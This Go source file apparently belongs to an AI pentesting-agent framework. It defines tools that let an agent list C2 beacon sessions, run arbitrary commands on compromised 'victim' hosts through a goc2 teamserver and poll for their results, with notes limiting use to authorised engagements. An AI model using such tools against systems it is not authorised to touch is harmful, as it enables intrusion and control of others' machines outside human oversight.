package agent

// tools_c2.go — the C2 command tools (talking to a separately running goc2-server admin API).
// The goc2-server contract: /api/v1/c2/*, Bearer auth, a {"data":...} envelope.
// c2_beacons lists sessions → c2_exec dispatches a command and polls for output → c2_tasks checks task state.

import (
	"context"
	"encoding/json"
	"fmt"
	"net/url"
	"strings"
	"time"

	"github.com/Autumn-27/artex/c2client"
	actool "github.com/Autumn-27/norma/tool"
)

// pickStr takes the first non-empty string from a map in the given key order.
func pickStr(m map[string]any, keys ...string) string {
	for _, k := range keys {
		if v, ok := m[k].(string); ok && v != "" {
			return v
		}
	}
	return ""
}

// c2ExecTool c2_exec: enqueue an exec task → poll /clients/{id}/tasks until a result arrives or it times out.
func (t *ToolSet) c2ExecTool() actool.CoreTool {
	return writeTool("c2_exec",
		"Dispatch a command to the given C2 beacon (session) and wait for its output. Get the session_id from c2_beacons first. The beacon executes the command on the victim host and the result is polled every 2 seconds for timeout seconds; if it has not finished, the task_id is returned for a later c2_tasks lookup. For authorised penetration-testing engagements only.",
		obj(map[string]any{
			"session_id": str("the beacon session ID (returned by c2_beacons)"),
			"cmd":        str("the command to execute"),
			"timeout":    intp("optional: seconds to wait for a result, default 30"),
		}, "session_id", "cmd"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if SandboxRequired() {
				return actool.Errorf("c2_exec is disabled on the panel in ARTEX_SANDBOX=required mode (Daytona/Docker/Kubernetes); drive C2 from inside the task sandbox via Bash"), nil
			}
			var a struct {
				SessionID string `json:"session_id"`
				Cmd       string `json:"cmd"`
				Timeout   int    `json:"timeout"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse arguments: " + err.Error()), nil
			}
			if strings.TrimSpace(a.SessionID) == "" || strings.TrimSpace(a.Cmd) == "" {
				return actool.Errorf("session_id and cmd are required"), nil
			}
			if a.Timeout <= 0 {
				a.Timeout = 30
			}
			if a.Timeout > 120 {
				a.Timeout = 120
			}
			cli := c2client.New(c2client.FromEnv())
			taskID, err := cli.EnqueueTask(ctx, a.SessionID, "exec", map[string]any{"cmd": a.Cmd})
			if err != nil {
				return actool.Errorf("failed to dispatch the task: " + err.Error()), nil
			}
			if taskID == "" {
				return actool.Errorf("the task was dispatched but the server returned no taskId; check with c2_tasks"), nil
			}
			deadline := time.Now().Add(time.Duration(a.Timeout) * time.Second)
			for time.Now().Before(deadline) {
				select {
				case <-ctx.Done():
					return actool.Errorf("cancelled (task_id=" + taskID + ", checkable with c2_tasks)"), nil
				case <-time.After(2 * time.Second):
				}
				tasks, err := cli.ListTasks(ctx, a.SessionID, url.Values{})
				if err != nil {
					continue // a polling hiccup is not fatal
				}
				for _, it := range tasks {
					tm, ok := it.(map[string]any)
					if !ok {
						continue
					}
					id := pickStr(tm, "taskId", "task_id", "id")
					if id != taskID {
						continue
					}
					status := pickStr(tm, "status", "state")
					out := pickStr(tm, "output", "result", "stdout", "response")
					done := status == "completed" || status == "done" || status == "success" || out != ""
					if !done {
						break // still running, keep waiting
					}
					if len(out) > 8000 {
						out = out[:8000] + "\n...(truncated)"
					}
					t.recordAction("c2_exec", "C2 command dispatched: "+truncateStr(strings.Join(strings.Fields(a.Cmd), " "), 80), map[string]any{
						"session_id": a.SessionID, "task_id": taskID, "cmd": truncateStr(a.Cmd, 200), "result": "ok",
					})
					return actool.Text(fmt.Sprintf("✅ c2_exec（%s @ %s）\n%s", taskID, a.SessionID, out)), nil
				}
			}
			t.recordAction("c2_exec", "C2 command dispatched (awaiting output): "+truncateStr(strings.Join(strings.Fields(a.Cmd), " "), 60), map[string]any{
				"session_id": a.SessionID, "task_id": taskID, "cmd": truncateStr(a.Cmd, 200), "result": "pending",
			})
			return actool.Text(fmt.Sprintf("⏳ No result within %ds. task_id=%s; look it up later with c2_tasks (session_id=%s).", a.Timeout, taskID, a.SessionID)), nil
		})
}

func (t *ToolSet) c2Tools() []actool.CoreTool {
	tools := []actool.CoreTool{
		readTool("c2_beacons",
			"List every beacon session currently on the C2 server (goc2 teamserver): raw fields such as session_id, host, user, IP, OS and last check-in. Errors when C2 is not running or unreachable. Then use c2_exec to dispatch a command to a session.",
			obj(map[string]any{}),
			func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
				if SandboxRequired() {
					return actool.Errorf("c2_beacons is disabled on the panel in ARTEX_SANDBOX=required mode (Daytona/Docker/Kubernetes); drive C2 from inside the task sandbox via Bash"), nil
				}
				cli := c2client.New(c2client.FromEnv())
				clients, err := cli.ListClients(ctx, url.Values{})
				if err != nil {
					return actool.Errorf("goc2 unreachable: " + err.Error()), nil
				}
				if len(clients) == 0 {
					return actool.Text("No active beacon sessions."), nil
				}
				b, _ := json.MarshalIndent(clients, "", "  ")
				return actool.Text(fmt.Sprintf("%d beacon sessions in total:\n%s", len(clients), string(b))), nil
			}),
		t.c2ExecTool(),
		readTool("c2_tasks",
			"Query a beacon session's task list and results (including the follow-up check after a c2_exec timeout). Pass task_id to look at just that task.",
			obj(map[string]any{
				"session_id": str("the beacon session ID"),
				"task_id":    str("optional: only this task"),
			}, "session_id"),
			func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
				if SandboxRequired() {
					return actool.Errorf("c2_tasks is disabled on the panel in ARTEX_SANDBOX=required mode (Daytona/Docker/Kubernetes); drive C2 from inside the task sandbox via Bash"), nil
				}
				var a struct {
					SessionID string `json:"session_id"`
					TaskID    string `json:"task_id"`
				}
				if err := json.Unmarshal(in, &a); err != nil {
					return actool.Errorf("failed to parse arguments: " + err.Error()), nil
				}
				if strings.TrimSpace(a.SessionID) == "" {
					return actool.Errorf("session_id is required"), nil
				}
				cli := c2client.New(c2client.FromEnv())
				params := url.Values{}
				if a.TaskID != "" {
					params.Set("taskId", a.TaskID)
				}
				tasks, err := cli.ListTasks(ctx, a.SessionID, params)
				if err != nil {
					return actool.Errorf("query failed: " + err.Error()), nil
				}
				b, _ := json.MarshalIndent(tasks, "", "  ")
				return actool.Text(fmt.Sprintf("%d tasks in total:\n%s", len(tasks), string(b))), nil
			}),
		readTool("c2_listeners",
			"List every listener on the C2 server (protocol/port/state).",
			obj(map[string]any{}),
			func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
				if SandboxRequired() {
					return actool.Errorf("c2_listeners is disabled on the panel in ARTEX_SANDBOX=required mode (Daytona/Docker/Kubernetes); drive C2 from inside the task sandbox via Bash"), nil
				}
				cli := c2client.New(c2client.FromEnv())
				listeners, err := cli.ListListeners(ctx)
				if err != nil {
					return actool.Errorf("goc2 unreachable: " + err.Error()), nil
				}
				if len(listeners) == 0 {
					return actool.Text("No listeners."), nil
				}
				b, _ := json.MarshalIndent(listeners, "", "  ")
				return actool.Text(fmt.Sprintf("%d listeners in total:\n%s", len(listeners), string(b))), nil
			}),
	}
	return tools
}
